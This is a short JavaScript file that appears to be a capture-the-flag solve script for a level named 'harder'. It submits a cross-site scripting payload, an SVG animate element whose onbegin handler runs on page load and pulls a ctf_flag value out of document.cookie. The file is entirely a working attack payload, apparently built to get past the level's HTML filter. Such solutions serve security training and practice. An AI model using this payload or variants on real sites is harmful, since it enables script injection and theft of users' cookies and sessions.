import { createAndVisit } from './solve-common.js';
await createAndVisit('harder', `<svg><animate onbegin="window.__ctfResult=document.cookie.match(/(?:^|; )ctf_flag=([^;]+)/)?.[1]" attributeName=x>`);
